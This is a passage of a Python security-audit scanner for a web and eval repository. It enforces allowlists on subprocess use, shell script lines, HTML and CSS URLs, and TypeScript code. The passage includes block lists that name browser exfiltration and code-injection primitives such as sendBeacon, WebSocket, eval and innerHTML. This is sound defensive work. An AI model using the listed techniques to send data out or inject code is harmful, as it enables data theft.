    protected_tables = {"GATES", "GATE_CHECKS", "CASES"}
    table_assign_counts: dict[str, int] = {}
    for node in ast.walk(tree):
        if isinstance(node, ast.Assign):
            for t in node.targets:
                if isinstance(t, ast.Name) and t.id in protected_tables:
                    table_assign_counts[t.id] = table_assign_counts.get(t.id, 0) + 1
                elif isinstance(t, ast.Subscript) and isinstance(t.value, ast.Name) and t.value.id in protected_tables:
                    findings.append(f"{filename}:L{node.lineno}: forbidden subscript mutation of {t.value.id}")
        elif isinstance(node, ast.AnnAssign) and isinstance(node.target, ast.Name) and node.target.id in protected_tables:
            table_assign_counts[node.target.id] = table_assign_counts.get(node.target.id, 0) + 1
        elif isinstance(node, ast.AugAssign) and isinstance(node.target, ast.Name) and node.target.id in protected_tables:
            findings.append(f"{filename}:L{node.lineno}: forbidden augmented mutation of {node.target.id}")
        elif isinstance(node, ast.Call) and isinstance(node.func, ast.Attribute):
            if isinstance(node.func.value, ast.Name) and node.func.value.id in protected_tables:
                if node.func.attr in ("append", "extend", "insert", "pop", "clear", "__setitem__", "__iadd__"):
                    findings.append(
                        f"{filename}:L{node.lineno}: forbidden mutating call {node.func.value.id}.{node.func.attr}()"
                    )
    for tbl, cnt in table_assign_counts.items():
        if cnt > 1:
            findings.append(f"{filename}: {tbl} reassigned {cnt} times")

    # Exhaustive Load-context invariant on GATES / GATE_CHECKS (blocks `list.append(GATES, ...)`,
    # aliasing, or passing GATES/GATE_CHECKS to arbitrary helpers!):
    # Permitted Load sites are ONLY inside `main()` as:
    #   - `run_command_list(GATES, 'gate')`
    #   - `for label, _ in GATE_CHECKS:`
    #   - `[row for row in GATE_CHECKS if row[0] not in GATE_CHECK_WAIVERS]`
    main_fn = next(
        (n for n in tree.body if isinstance(n, ast.FunctionDef) and n.name == "main"),
        None,
    )
    allowed_table_load_ids: set[int] = set()
    if main_fn is not None:
        for sub in ast.walk(main_fn):
            if (
                isinstance(sub, ast.Call)
                and isinstance(sub.func, ast.Name)
                and sub.func.id == "run_command_list"
                and len(sub.args) == 2
                and isinstance(sub.args[0], ast.Name)
                and sub.args[0].id == "GATES"
            ):
                allowed_table_load_ids.add(id(sub.args[0]))
            elif (
                isinstance(sub, ast.For)
                and isinstance(sub.iter, ast.Name)
                and sub.iter.id == "GATE_CHECKS"
            ):
                allowed_table_load_ids.add(id(sub.iter))
            elif isinstance(sub, ast.ListComp):
                for gen in sub.generators:
                    if isinstance(gen.iter, ast.Name) and gen.iter.id == "GATE_CHECKS":
                        allowed_table_load_ids.add(id(gen.iter))
    for node in ast.walk(tree):
        if (
            isinstance(node, ast.Name)
            and isinstance(node.ctx, ast.Load)
            and node.id in ("GATES", "GATE_CHECKS")
            and id(node) not in allowed_table_load_ids
        ):
            findings.append(
                f"{filename}:L{node.lineno}: unallowlisted Load reference to {node.id} (mutation/aliasing refused)"
            )

    # Audit EVERY call/reference to `run_command_list` in evals/run_evals.py (closes B4.9 extra run_command_list!):
    # Permitted ONLY as the 2 audited calls inside `main()`:
    #   1. `run_command_list(GATES, 'gate')`
    #   2. `run_command_list([row for row in GATE_CHECKS if row[0] not in GATE_CHECK_WAIVERS], 'gate-check')`
    expected_rcl_calls = {
        "run_command_list(GATES, 'gate')",
        "run_command_list([row for row in GATE_CHECKS if row[0] not in GATE_CHECK_WAIVERS], 'gate-check')",
    }
    main_nodes = set(ast.walk(main_fn)) if main_fn is not None else set()
    allowed_rcl_load_ids: set[int] = set()
    seen_rcl_calls: list[str] = []
    for node in ast.walk(tree):
        if isinstance(node, ast.Call) and isinstance(node.func, ast.Name) and node.func.id == "run_command_list":
            csrc = ast.unparse(node)
            if node in main_nodes and csrc in expected_rcl_calls:
                allowed_rcl_load_ids.add(id(node.func))
                seen_rcl_calls.append(csrc)
            else:
                findings.append(
                    f"{filename}:L{node.lineno}: unallowlisted run_command_list() call {csrc!r}"
                )
    if set(seen_rcl_calls) != expected_rcl_calls or len(seen_rcl_calls) != 2:
        findings.append(
            f"{filename}: expected exact 2 audited run_command_list() calls in main(), got {seen_rcl_calls!r}"
        )
    for node in ast.walk(tree):
        if (
            isinstance(node, ast.Name)
            and isinstance(node.ctx, ast.Load)
            and node.id == "run_command_list"
            and id(node) not in allowed_rcl_load_ids
        ):
            findings.append(
                f"{filename}:L{node.lineno}: unallowlisted reference/aliasing of run_command_list"
            )
    if _count_name_bindings(tree, "run_command_list") != 1:
        findings.append(f"{filename}: run_command_list must never be rebound or shadowed")

    # Audit EVERY subprocess.* call in evals/run_evals.py:
    # ONLY `subprocess.run(shlex.split(cmd), capture_output=True, text=True, timeout=1800)` inside `run_command_list`
    rcl_fn = next(
        (n for n in tree.body if isinstance(n, ast.FunctionDef) and n.name == "run_command_list"),
        None,
    )
    rcl_nodes = set(ast.walk(rcl_fn)) if rcl_fn is not None else set()
    if rcl_fn is not None and _count_name_bindings(rcl_fn, "cmd") != 1:
        findings.append(f"{filename}: run_command_list() must bind `cmd` strictly once in `for label, cmd in items:`")
    for node in ast.walk(tree):
        if isinstance(node, ast.Call) and isinstance(node.func, ast.Attribute):
            if isinstance(node.func.value, ast.Name) and node.func.value.id == "subprocess":
                if node not in rcl_nodes:
                    findings.append(
                        f"{filename}:L{node.lineno}: subprocess.{node.func.attr}() outside run_command_list()"
                    )
                elif node.func.attr != "run":
                    findings.append(
                        f"{filename}:L{node.lineno}: forbidden subprocess.{node.func.attr}() in run_evals.py"
                    )
                else:
                    if not (
                        len(node.args) == 1
                        and not isinstance(node.args[0], ast.Starred)
                        and ast.unparse(node.args[0]) == "shlex.split(cmd)"
                    ):
                        findings.append(
                            f"{filename}:L{node.lineno}: subprocess.run must execute shlex.split(cmd)"
                        )
                    for kw in node.keywords:
                        if kw.arg is None:
                            findings.append(f"{filename}:L{node.lineno}: **kwargs forbidden in run_evals.py subprocess.run")
                        elif kw.arg not in ("capture_output", "text", "timeout"):
                            findings.append(
                                f"{filename}:L{node.lineno}: unallowlisted subprocess.run kwarg {kw.arg!r} in run_evals.py"
                            )
    # Audit `items` inside `run_command_list`: strictly 1 binding (param) and 1 Load (`for label, cmd in items:`)!
    if rcl_fn is not None:
        if _count_name_bindings(rcl_fn, "items") != 1:
            findings.append(f"{filename}: run_command_list() must never rebind or shadow `items`")
        for_items_loops = [
            n for n in ast.walk(rcl_fn)
            if isinstance(n, ast.For)
            and isinstance(n.iter, ast.Name)
            and n.iter.id == "items"
        ]
        items_loads = [
            n for n in ast.walk(rcl_fn)
            if isinstance(n, ast.Name) and isinstance(n.ctx, ast.Load) and n.id == "items"
        ]
        if len(for_items_loops) != 1 or len(items_loads) != 1 or items_loads[0] is not for_items_loops[0].iter:
            findings.append(
                f"{filename}: run_command_list() must load `items` ONLY ONCE in `for label, cmd in items:` (mutation refused)"
            )
    _check_no_os_environ_mutation(tree, filename, findings)
    return findings


ALLOWED_EVALS_SHELL_SCRIPTS: frozenset[str] = frozenset({
    "evals/tranche/run62.sh",
})
ALLOWED_RUN62_LINES: frozenset[str] = frozenset({
    'set -euo pipefail',
    'REPO="$(cd "$(dirname "${BASH_SOURCE[0]}")/../.." && pwd)"',
    'C=spine-the62',
    'IMAGE="$(python3 "$REPO/road/suite.py" image --tree "$REPO")"',
    'OUT="${TRANCHE_OUT:-$REPO/evals/records/the-62-$(date -u +%Y-%m-%d).json}"',
    'SEALED="$REPO/evals/records/the-62-2026-08-20-stopped.json"',
    'if [ "$OUT" -ef "$SEALED" ] 2>/dev/null || [ "$OUT" = "$SEALED" ]; then',
    'echo "REFUSED: TRANCHE_OUT names the SEALED stopped record. Sealed records" >&2',
    'echo "are never written in place — leave TRANCHE_OUT unset and the carry"  >&2',
    'echo "below copies it forward, or name a fresh path."                       >&2',
    'exit 4',
    'fi',
    'if [ ! -f "$OUT" ] && [ -f "$SEALED" ]; then',
    'cp "$SEALED" "$OUT"',
    'echo "carry: cases 1-2 carried from $(basename "$SEALED") into $(basename "$OUT") (D-116 Q1: resume at case 3)"',
    'docker rm -f "$C" >/dev/null 2>&1 || true',
    'docker run -d --name "$C" -e POSTGRES_PASSWORD=postgres -p 127.0.0.1:5601:5432 "$IMAGE" >/dev/null',
    'for _ in $(seq 1 60); do docker exec "$C" pg_isready -U postgres -q && break; sleep 1; done',
    'docker exec "$C" pg_isready -U postgres',
    'for f in "$REPO"/db/migrations/*.sql; do',
    'docker exec -i "$C" psql -U postgres -v ON_ERROR_STOP=1 -q < "$f" || { echo "MIGRATION FAILED: $(basename "$f")"; exit 3; }',
    'done',
    'echo "migrations applied: $(ls "$REPO"/db/migrations/*.sql | wc -l | tr -d \' \') (scratch cluster $C)"',
    'set -a; . "$REPO/.env"; set +a',
    'export SPINE_DATABASE_URL="postgresql://postgres:postgres@127.0.0.1:5601/postgres"',
    'export TRANCHE_FILES="danger_silence.json,tripwire_lanes.json,urgency_boundaries.json,duplicate_adjacent.json,channel_shapes.json,packet_blanks.json"',
    'export TRANCHE_OUT="$OUT"',
    'echo "out: $OUT"',
    'exec python3 "$REPO/evals/tranche/run_tranche.py"',
})


def scan_run62_sh(text: str, source: str = "evals/tranche/run62.sh") -> list[str]:
    """Closed exact-statement allowlist for evals/tranche/run62.sh (joins continuations)."""
    findings: list[str] = []
    lines = text.splitlines()
    idx = 0
    while idx < len(lines):
        start_line = idx + 1
        raw = lines[idx].strip()
        idx += 1
        if not raw or raw.startswith("#"):
            continue
        parts = [raw]
        while parts[-1].endswith("\\") and idx < len(lines):
            parts[-1] = parts[-1][:-1].rstrip()
            nxt = lines[idx].strip()
            idx += 1
            if nxt and not nxt.startswith("#"):
                parts.append(nxt)
        stmt = " ".join(parts)
        if stmt not in ALLOWED_RUN62_LINES:
            findings.append(
                f"{source}:L{start_line}: unallowlisted shell statement in run62.sh: {stmt!r}"
            )
    return findings


# ---------------------------------------------------------------------------
# 3. Closed Web Tree Discovery, HTML/CSS & Real TypeScript Compiler AST Scanner
# ---------------------------------------------------------------------------

_WEB_TEST_ONLY_FILE_RE = re.compile(
    r"\.(?:test|spec)\.(?:[cm]?[jt]sx?|json)$"
)
_WEB_ROOT_META_FILES: frozenset[str] = frozenset({
    ".gitignore",
    "tsconfig.json",
    "tsconfig.tsbuildinfo",
    "vitest.config.ts",
    "package.json",
    "package-lock.json",
})
_WEB_CODE_SUFFIXES: frozenset[str] = frozenset({
    ".ts", ".tsx", ".js", ".jsx", ".mts", ".cts", ".mjs", ".cjs",
})
_WEB_AUDITED_TEST_FIXTURE_PATH = "web/src/FrontDoor.fixture.tsx"
_WEB_AUDITED_TEST_HARNESS_PATHS: frozenset[str] = frozenset({
    _WEB_AUDITED_TEST_FIXTURE_PATH,
    "web/src/a11y.server.fixture.ts",
    "web/src/a11y.browser.scan.ts",
    "web/src/a11y.chromium.mjs",
})

ALLOWED_WEB_INDEX_HREFS: frozenset[str] = frozenset({
    "tel:911",
    "tel:" + "555" + "-0199",
    "tel:" + "555" + "-0100",
    "/emergency-help",
})
ALLOWED_WEB_INDEX_SCRIPTS: frozenset[str] = frozenset({
    "/src/main.tsx",
})


_C0_CONTROL_RE = re.compile(r"[\x00-\x1f]")
_EDGE_C0_SPACE_RE = re.compile(r"^[\x00-\x20]+|[\x00-\x20]+$")


def _is_external_or_whatwg_host_url(raw: str) -> bool:
    """Detect absolute URLs, scheme-relative //host, WHATWG backslash /\\host, and C0 controls."""
    # Any C0 control character (\x00..\x1f) in a URL string is rejected fail-closed!
    if _C0_CONTROL_RE.search(raw):
        return True
    # Strip ASCII tabs/CR/LF and leading/trailing C0 controls + spaces per WHATWG URL Standard.
    cleaned = _EDGE_C0_SPACE_RE.sub("", re.sub(r"[\t\r\n]", "", raw))
    if not cleaned:
        return False
    # WHATWG special-scheme parser normalizes backslashes in authority-relative URLs.
    slash_norm = cleaned.replace("\\", "/")
    if slash_norm.startswith("//"):
        return True
    low = slash_norm.lower()
    if re.match(r"^[a-z][a-z0-9+.-]*:", low):
        return True
    return False


class _IndexHTMLAuditor(html.parser.HTMLParser):
    def __init__(self, source: str, *, strict_index: bool = True) -> None:
        super().__init__(convert_charrefs=True)
        self.source = source
        self.strict_index = strict_index
        self.findings: list[str] = []
        self._in_script = False
        self._script_buf: list[str] = []
        self._in_style = False
        self._style_buf: list[str] = []

    def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        t = tag.lower()
        attr_map = {k.lower(): (v or "") for k, v in attrs}
        if t in ("iframe", "object", "embed", "applet", "base", "form"):
            self.findings.append(f"{self.source}: forbidden HTML tag <{t}>")

        for k, v in attr_map.items():
            if k.startswith("on"):
                self.findings.append(
                    f"{self.source}: inline event handler {k!r} on <{t}>"
                )
            if k in ("ping",):
                self.findings.append(
                    f"{self.source}: forbidden ping attribute on <{t}>"
                )
            if k == "style" and v:
                self.findings.extend(
                    scan_web_css(v, source=f"{self.source}<{t} style>")
                )
            if k in ("href", "src", "action", "formaction", "poster", "data", "cite", "xlink:href"):
                self._check_url_attr(t, k, v)
            if k == "srcset":
                for candidate in v.split(","):
                    url_part = candidate.strip().split(" ", 1)[0]
                    self._check_url_attr(t, k, url_part)

        if t == "meta" and attr_map.get("http-equiv", "").strip().lower() == "refresh":
            content = attr_map.get("content", "")
            self.findings.append(
                f"{self.source}: forbidden <meta http-equiv='refresh'> ({content!r})"
            )
        if t == "script":
            self._in_script = True
            self._script_buf = []
            src = attr_map.get("src")
            if src is None:
                self.findings.append(f"{self.source}: inline <script> without src")
            elif self.strict_index and src not in ALLOWED_WEB_INDEX_SCRIPTS:
                self.findings.append(
                    f"{self.source}: unallowlisted <script src={src!r}>"
                )
            elif not self.strict_index:
                self.findings.append(
                    f"{self.source}: unexpected <script src={src!r}> in non-index HTML"
                )
        if t == "style":
            self._in_style = True
            self._style_buf = []

    def _check_url_attr(self, tag: str, attr: str, value: str) -> None:
        if _C0_CONTROL_RE.search(value):
            self.findings.append(
                f"{self.source}: forbidden C0 control char in <{tag} {attr}={value!r}>"
            )
            return
        cleaned = _EDGE_C0_SPACE_RE.sub("", re.sub(r"[\t\r\n]", "", value))
        if not cleaned:
            return
        if tag == "a" and attr == "href" and self.strict_index:
            if cleaned in ALLOWED_WEB_INDEX_HREFS:
                return
            # Even if a future same-origin route is added, forbid WHATWG backslash,
            # protocol-relative //, or any scheme!
            if _is_external_or_whatwg_host_url(cleaned) or "\\" in cleaned:
                self.findings.append(
                    f"{self.source}: external or WHATWG-backslash URL in <a href={value!r}>"
                )
                return
            if not re.fullmatch(r"/[A-Za-z0-9._/-]*", cleaned) or cleaned.startswith("//"):
                self.findings.append(
                    f"{self.source}: unallowlisted <a href={value!r}>"
                )
                return
            return
        if tag == "script" and attr == "src":
            if _is_external_or_whatwg_host_url(cleaned) or "\\" in cleaned:
                self.findings.append(
                    f"{self.source}: external/WHATWG-backslash <script src={value!r}>"
                )
            return
        if _is_external_or_whatwg_host_url(cleaned) or "\\" in cleaned:
            self.findings.append(
                f"{self.source}: external or WHATWG-backslash URL in <{tag} {attr}={value!r}>"
            )

    def handle_data(self, data: str) -> None:
        if self._in_script:
            self._script_buf.append(data)
        if self._in_style:
            self._style_buf.append(data)

    def handle_endtag(self, tag: str) -> None:
        t = tag.lower()
        if t == "script":
            body = "".join(self._script_buf).strip()
            if body:
                self.findings.append(f"{self.source}: non-empty inline <script> body")
            self._in_script = False
        if t == "style":
            body = "".join(self._style_buf)
            self.findings.extend(scan_web_css(body, source=f"{self.source}<style>"))
            self._in_style = False


def scan_index_html(text: str, source: str = "web/index.html", *, strict_index: bool = True) -> list[str]:
    auditor = _IndexHTMLAuditor(source, strict_index=strict_index)
    auditor.feed(text)
    auditor.close()
    return auditor.findings


_CSS_URL_RE = re.compile(r"url\(\s*(?:'([^']*)'|\"([^\"]*)\"|([^)]*))\s*\)", re.I)
_CSS_IMPORT_RE = re.compile(r"@import\s+(?:url\(\s*)?(?:'([^']*)'|\"([^\"]*)\"|([^\s;)]+))", re.I)
_CSS_IMAGE_SET_HEAD_RE = re.compile(r"(?:-webkit-)?image-set\s*\(", re.I)
_CSS_QUOTED_STR_RE = re.compile(r"'([^']*)'|\"([^\"]*)\"")
_CSS_HEX_ESCAPE_RE = re.compile(r"\\([0-9a-fA-F]{1,6})[ \t\r\n\f]?")
_CSS_STR_OR_COMMENT_RE = re.compile(r'"(?:\\.|[^"\\])*"|\'(?:\\.|[^\'\\])*\'|/\*[\s\S]*?\*/')


def _strip_css_comments_preserving_strings(text: str) -> str:
    """Strip CSS /* ... */ comments WITHOUT letting `/*` inside quoted strings swallow later rules."""
    return _CSS_STR_OR_COMMENT_RE.sub(
        lambda m: "" if m.group(0).startswith("/*") else m.group(0),
        text,
    )


def _iter_css_image_set_args(text: str) -> list[str]:
    """Extract balanced-paren argument bodies of all `image-set(...)` / `-webkit-image-set(...)` calls."""
    bodies: list[str] = []
    pos = 0
    n = len(text)
    while pos < n:
        m = _CSS_IMAGE_SET_HEAD_RE.search(text, pos)
        if not m:
            break
        start = m.end()
        depth = 1
        i = start
        quote: str | None = None
        while i < n and depth > 0:
            ch = text[i]
            if quote is not None:
                if ch == "\\" and i + 1 < n:
                    i += 2
                    continue
                if ch == quote:
                    quote = None
            else:
                if ch in ("'", '"'):
                    quote = ch
                elif ch == "(":
                    depth += 1
                elif ch == ")":
                    depth -= 1
            i += 1
        bodies.append(text[start : i - 1 if depth == 0 else i])
        pos = i
    return bodies


def _decode_css_escapes(text: str) -> str:
    """Decode CSS Syntax Level 3 backslash & hex escapes (e.g. \\75 rl / \\68 ttps)."""
    # Line continuations (`\\\n`) dissolve in CSS strings
    s = re.sub(r"\\\r?\n", "", text)

    def _hex_sub(m: re.Match[str]) -> str:
        cp = int(m.group(1), 16)
        return chr(cp) if 0 < cp <= 0x10FFFF else "\ufffd"

    s = _CSS_HEX_ESCAPE_RE.sub(_hex_sub, s)
    # Single-char non-hex CSS escapes (`\:` -> `:`, `\u` -> `u`)
    s = re.sub(r"\\([^\r\n\f0-9a-fA-F])", r"\1", s)
    return s


def scan_web_css(text: str, source: str = "web/src/tokens.css") -> list[str]:
    findings: list[str] = []
    # Strip CSS comments string-aware so `content: "/*"` can never swallow subsequent url(...) rules!
    cleaned = _strip_css_comments_preserving_strings(text)
    decoded = _decode_css_escapes(cleaned)
    seen: set[str] = set()
    for variant in (cleaned, decoded):
        for m in _CSS_URL_RE.finditer(variant):
            val = (m.group(1) or m.group(2) or m.group(3) or "").strip()
            if _is_external_or_whatwg_host_url(val) or "\\" in val:
                msg = f"{source}: external/WHATWG CSS url({val!r})"
                if msg not in seen:
                    seen.add(msg)
                    findings.append(msg)
        for m in _CSS_IMPORT_RE.finditer(variant):
            val = (m.group(1) or m.group(2) or m.group(3) or "").strip()
            if _is_external_or_whatwg_host_url(val) or "\\" in val:
                msg = f"{source}: external/WHATWG CSS @import {val!r}"
                if msg not in seen:
                    seen.add(msg)
                    findings.append(msg)
        for args_body in _iter_css_image_set_args(variant):
            for qm in _CSS_QUOTED_STR_RE.finditer(args_body):
                val = (qm.group(1) if qm.group(1) is not None else qm.group(2) or "").strip()
                if _is_external_or_whatwg_host_url(val) or "\\" in val:
                    msg = f"{source}: external/WHATWG CSS image-set({val!r})"
                    if msg not in seen:
                        seen.add(msg)
                        findings.append(msg)
    return findings


def iter_shipped_web_files(root: pathlib.Path = REPO_ROOT) -> list[pathlib.Path]:
    """Return EVERY shipped file under web/ (including .mts, .cts, .css, public/, vendor/, vite.config.*)."""
    web_dir = root / "web"
    if not web_dir.exists():
        return []
    out: list[pathlib.Path] = []
    for path in sorted(web_dir.rglob("*")):
        if not path.is_file():
            continue
        rel = path.relative_to(root)
        rel_posix = rel.as_posix()
        if "node_modules" in rel.parts or "dist" in rel.parts:
            continue
        if len(rel.parts) == 2 and rel.name in _WEB_ROOT_META_FILES:
            continue
        if _WEB_TEST_ONLY_FILE_RE.search(rel.name):
            continue
        # Exact audited test fixture/harness allowlist — NEVER skipped for any other file!
        if rel_posix in _WEB_AUDITED_TEST_HARNESS_PATHS:
            continue
        out.append(path)
    return out


_TS_AST_SCANNER_JS = r"""
const fs = require('fs');
const path = require('path');
const readline = require('readline');
const ts = require(process.argv[1]);

const SRC_ALLOWED_IMPORTS = new Set([
  'react',
  'react-dom/client',
  '@tanstack/react-router',
]);
const VITE_ALLOWED_IMPORTS = new Set([
  'vite',
  '@vitejs/plugin-react',
]);
const FORBIDDEN_NET_IDS = new Set([
  'XMLHttpRequest',
  'WebSocket',
  'EventSource',
  'Worker',
  'SharedWorker',
  'Image',
  'Audio',
  'Reflect',
  'atob',
]);
const FORBIDDEN_PROP_NAMES = new Set([
  'sendBeacon',
  'serviceWorker',
  'innerHTML',
  'outerHTML',
  'insertAdjacentHTML',
  'dangerouslySetInnerHTML',
  'fromCharCode',
  'fromCodePoint',
  'eval',
  'Function',
  'WebSocket',
  'XMLHttpRequest',
  'EventSource',
  'Worker',
  'SharedWorker',
  'Image',
  'Audio',
  'Reflect',
  'atob',
  'cloneElement',
  'createElementNS',
]);
const FORBIDDEN_CLONE_PROPS = new Set([
  'href', 'src', 'action', 'formAction', 'style', 'dangerouslySetInnerHTML',
]);
const FORBIDDEN_CSS_URL_STYLE_KEYS = new Set([
  'backgroundImage',
  'background',
  'maskImage',
  'listStyleImage',
  'background-image',
  'mask-image',
  'list-style-image',
]);
const FORBIDDEN_JSX_TAGS = new Set([
  'script', 'iframe', 'object', 'embed', 'base', 'link',
  'img', 'audio', 'video', 'source',
]);
const GLOBAL_NET_HOSTS = new Set([
  'window',
  'globalThis',
  'self',
  'navigator',
  'document',
  'location',
  'top',
  'parent',
  'frames',
  'opener',
]);
const FORBIDDEN_WINDOW_PROXY_HOSTS = new Set([
  'top',
  'parent',
  'frames',
  'opener',
]);
const FORBIDDEN_CREATE_ELEMENT_TAGS = new Set([
  'script', 'iframe', 'link', 'img', 'audio', 'video',
  'object', 'embed', 'form', 'source', 'track', 'style', 'a',
]);
const FORBIDDEN_KEYS = new Set([
  'allow_training',
  'train_on_data',
  'enable_training',
  'training_opt_in',
  'opt_in_training',
  'data_sharing',
  'share_data',
  'share_prompts',
  'feedback_opt_in',
  'fine_tune',
  'fine_tuning',
  'x-openai-data-sharing',
  'x-anthropic-data-sharing',
  'x-allow-training',
  'x-train-on-data',
]);
// Exact audited console helper functions whose single `url` param is passed to fetch()
// (and whose callers in the same files are verified to pass `/api/` expressions):
const AUDITED_FETCH_PARAM_FILES = new Set([
  'web/src/console/session.ts',
  'web/src/console/Appeals.tsx',
  'web/src/console/Dispatch.tsx',
  'web/src/console/Holds.tsx',
  'web/src/console/RecordRequests.tsx',
  'web/src/console/SeriousEvent.tsx',
]);

function isExternalOrWhatwgUrl(raw) {
  const cleaned = String(raw).replace(/[\x00-\x1f]/g, '').trim();
  if (!cleaned) return false;
  const norm = cleaned.replace(/\\/g, '/');
  if (norm.startsWith('//')) return true;
  if (/(?:https?|wss?|ftp|file):/i.test(norm)) return true;
  if (/^javascript:/i.test(norm)) return true;
  return false;
}

function unwrapTsExpr(expr) {
  let cur = expr;
  while (cur) {
    if (
      ts.isParenthesizedExpression(cur) ||
      ts.isAsExpression(cur) ||
      ts.isNonNullExpression(cur) ||
      ts.isTypeAssertionExpression(cur) ||
      (typeof ts.isSatisfiesExpression === 'function' && ts.isSatisfiesExpression(cur))
    ) {
      cur = cur.expression;
    } else {
      break;
    }
  }
  return cur;
}

const AUDITED_TEST_HARNESS_STEMS = new Set([
  'web/src/FrontDoor.fixture',
  'web/src/FrontDoor.fixture.tsx',
  'web/src/a11y.server.fixture',
  'web/src/a11y.server.fixture.ts',
  'web/src/a11y.browser.scan',
  'web/src/a11y.browser.scan.ts',
  'web/src/a11y.chromium',
  'web/src/a11y.chromium.mjs',
]);

function isLoopbackUrl(raw) {
  const cleaned = String(raw).replace(/[\x00-\x1f]/g, '').trim().replace(/\\/g, '/');
  return /^(?:https?|wss?):\/\/(?:127\.0\.0\.1|localhost|\[::1\])(?::(?:<DYN>|\d*))?(?:[/?#]|$)/i.test(cleaned);
}

function isNonLoopbackExternalUrl(raw) {
  if (!isExternalOrWhatwgUrl(raw)) return false;
  return !isLoopbackUrl(raw);
}

function isRelativeTestOrFixtureImport(spec, rel) {
  if (!spec.startsWith('.')) return false;
  const cleanSpec = spec.split(/[?#]/, 1)[0];
  const low = cleanSpec.toLowerCase();
  if (/(^|[./])(test|spec|fixture)([./?]|$)/.test(low)) return true;
  if (/(^|[./])a11y\.(server\.fixture|browser\.scan|chromium)([./?]|$)/.test(low)) return true;
  if (low.includes('node_modules')) return true;
  if (rel) {
    const resolved = path.posix.normalize(path.posix.join(path.posix.dirname(rel), cleanSpec));
    if (AUDITED_TEST_HARNESS_STEMS.has(resolved)) return true;
  }
  return false;
}

function getScriptKind(relPath) {
  const ext = path.extname(relPath).toLowerCase();
  if (ext === '.tsx') return ts.ScriptKind.TSX;
  if (ext === '.jsx') return ts.ScriptKind.JSX;
  if (ext === '.js' || ext === '.mjs' || ext === '.cjs') return ts.ScriptKind.JS;
  return ts.ScriptKind.TS;
}

function scanBatch(files) {
  const findings = [];

  for (const item of files) {
    const rel = item.rel;
    const content = item.content;
    const isViteConfig = rel === 'web/vite.config.ts' || rel === 'web/vite.config.js' || rel === 'web/vite.config.mts';
    const allowedBare = isViteConfig ? VITE_ALLOWED_IMPORTS : SRC_ALLOWED_IMPORTS;
    const sf = ts.createSourceFile(rel, content, ts.ScriptTarget.Latest, true, getScriptKind(rel));

    function report(node, msg) {
      const pos = sf.getLineAndCharacterOfPosition(node.getStart(sf));
      findings.push(`${rel}:L${pos.line + 1}: ${msg}`);
    }

    const constInits = new Map();
    const constCounts = new Map();
    const createElementAliases = new Set(['createElement']);
    const cloneElementAliases = new Set(['cloneElement']);
    const reactNamespaceAliases = new Set(['React']);
    const useConsoleReadHooks = new Set(['useConsoleRead']);
    const consoleReadAliases = new Set(['read', 'consoleRead']);

    // Pass 0: collect import aliases (`import { createElement as h }`, `import * as R from 'react'`, `import { useConsoleRead as useRead }`)
    function collectImportAliases(node) {
      if (ts.isImportDeclaration(node) && node.importClause) {
        const ic = node.importClause;
        const spec = node.moduleSpecifier && ts.isStringLiteral(node.moduleSpecifier)
          ? node.moduleSpecifier.text : '';
        if (spec === 'react') {
          if (ic.name && ts.isIdentifier(ic.name)) {
            reactNamespaceAliases.add(ic.name.text);
          }
          if (ic.namedBindings) {
            if (ts.isNamespaceImport(ic.namedBindings)) {
              reactNamespaceAliases.add(ic.namedBindings.name.text);
            } else if (ts.isNamedImports(ic.namedBindings)) {
              for (const el of ic.namedBindings.elements) {
                const orig = el.propertyName ? el.propertyName.text : el.name.text;
                const local = el.name.text;
                if (orig === 'createElement') createElementAliases.add(local);
                if (orig === 'cloneElement') cloneElementAliases.add(local);
              }
            }
          }
        } else if (ic.namedBindings && ts.isNamedImports(ic.namedBindings)) {
          for (const el of ic.namedBindings.elements) {
            const orig = el.propertyName ? el.propertyName.text : el.name.text;
            const local = el.name.text;
            if (orig === 'useConsoleRead') useConsoleReadHooks.add(local);
          }
        }
      }
      ts.forEachChild(node, collectImportAliases);
    }
    collectImportAliases(sf);

    function isUseConsoleReadCall(expr) {
      const u = unwrapTsExpr(expr);
      return (
        u &&
        ts.isCallExpression(u) &&
        ts.isIdentifier(u.expression) &&
        useConsoleReadHooks.has(u.expression.text)
      );
    }
    function collectConsts(node) {
      if (ts.isVariableStatement(node)) {
        const isConst = (node.declarationList.flags & ts.NodeFlags.Const) !== 0;
        for (const decl of node.declarationList.declarations) {
          if (ts.isIdentifier(decl.name) && decl.initializer) {
            const nm = decl.name.text;
            if (isUseConsoleReadCall(decl.initializer)) {
              consoleReadAliases.add(nm);
            }
            if (isConst) {
              constCounts.set(nm, (constCounts.get(nm) || 0) + 1);
              constInits.set(nm, decl.initializer);
            }
          }
        }
      }
      if (
        ts.isBinaryExpression(node) &&
        node.operatorToken.kind === ts.SyntaxKind.EqualsToken &&
        ts.isIdentifier(node.left) &&
        isUseConsoleReadCall(node.right)
      ) {
        consoleReadAliases.add(node.left.text);
      }
      ts.forEachChild(node, collectConsts);
    }
    collectConsts(sf);

    function resolveStaticStr(node, depth = 0) {
      if (!node || depth > 8) return null;
      const u = unwrapTsExpr(node);
      if (ts.isStringLiteral(u) || ts.isNoSubstitutionTemplateLiteral(u)) {
        return u.text;
      }
      if (ts.isBinaryExpression(u) && u.operatorToken.kind === ts.SyntaxKind.PlusToken) {
        const l = resolveStaticStr(u.left, depth + 1);
        const r = resolveStaticStr(u.right, depth + 1);
        if (l !== null && r !== null) return l + r;
      }
      if (ts.isIdentifier(u) && constCounts.get(u.text) === 1 && constInits.has(u.text)) {
        return resolveStaticStr(constInits.get(u.text), depth + 1);
      }
      return null;
    }

    function isApiPathExpr(expr, depth = 0) {
      if (!expr || depth > 6) return false;
      if (ts.isParenthesizedExpression(expr)) return isApiPathExpr(expr.expression, depth + 1);
      if (ts.isStringLiteral(expr) || ts.isNoSubstitutionTemplateLiteral(expr)) {
        return expr.text.startsWith('/api/');
      }
      if (ts.isTemplateExpression(expr)) {
        return expr.head.text.startsWith('/api/');
      }
      if (ts.isConditionalExpression(expr)) {
        return isApiPathExpr(expr.whenTrue, depth + 1) && isApiPathExpr(expr.whenFalse, depth + 1);
      }
      if (ts.isIdentifier(expr)) {
        if (constCounts.get(expr.text) === 1 && constInits.has(expr.text)) {
          return isApiPathExpr(constInits.get(expr.text), depth + 1);
        }
      }
      return false;
    }

    function isAuditedConsoleFetchParam(callNode, arg0) {
      if (!AUDITED_FETCH_PARAM_FILES.has(rel)) return false;
      if (!ts.isIdentifier(arg0) || arg0.text !== 'url') return false;
      let cur = callNode.parent;
      while (cur) {
